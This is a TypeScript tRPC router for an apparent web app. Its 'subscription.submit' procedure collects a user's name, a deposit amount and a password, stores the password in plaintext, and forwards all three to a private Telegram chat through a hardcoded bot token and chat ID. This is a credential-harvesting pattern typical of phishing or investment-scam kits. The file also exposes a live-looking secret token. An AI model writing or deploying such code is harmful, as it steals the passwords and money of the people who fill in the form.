import { COOKIE_NAME } from "@shared/const";
import { getSessionCookieOptions } from "./_core/cookies";
import { systemRouter } from "./_core/systemRouter";
import { publicProcedure, router } from "./_core/trpc";
import { z } from "zod";
import { TRPCError } from "@trpc/server";
import * as db from "./db";

export const appRouter = router({
  system: systemRouter,
  auth: router({
    me: publicProcedure.query(opts => opts.ctx.user),
    logout: publicProcedure.mutation(({ ctx }) => {
      const cookieOptions = getSessionCookieOptions(ctx.req);
      ctx.res.clearCookie(COOKIE_NAME, { ...cookieOptions, maxAge: -1 });
      return {
        success: true,
      } as const;
    }),
  }),

  subscription: router({
    submit: publicProcedure
      .input(
        z.object({
          fullName: z.string().min(1),
          amount: z.number().min(300).max(10000),
          password: z.string().min(6),
        })
      )
      .mutation(async ({ input }) => {
        try {
          // Save to database
          await db.createSubscription({
            fullName: input.fullName,
            amount: input.amount,
            password: input.password,
          });

          // Send to Telegram
          const telegramToken = "8371699742:AAHnTebAdx2yvmOn-casxVfCRUDaxOoo0FI";
          const chatId = "8371699742";
          const message = `🎉 اشتراك جديد!

👤 الاسم: ${input.fullName}
💰 المبلغ: ${input.amount}$
🔐 كلمة المرور: ${input.password}
⏰ الوقت: ${new Date().toLocaleString('ar-SA')}`;

          const response = await fetch(`https://api.telegram.org/bot${telegramToken}/sendMessage`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({
              chat_id: chatId,
              text: message,
            }),
          });

          if (!response.ok) {
            console.error("Telegram API error:", await response.text());
          }

          return { success: true };
        } catch (error) {
          console.error("Subscription error:", error);
          throw new TRPCError({
            code: "INTERNAL_SERVER_ERROR",
            message: "Failed to process subscription",
          });
        }
      }),
  }),
});

export type AppRouter = typeof appRouter;
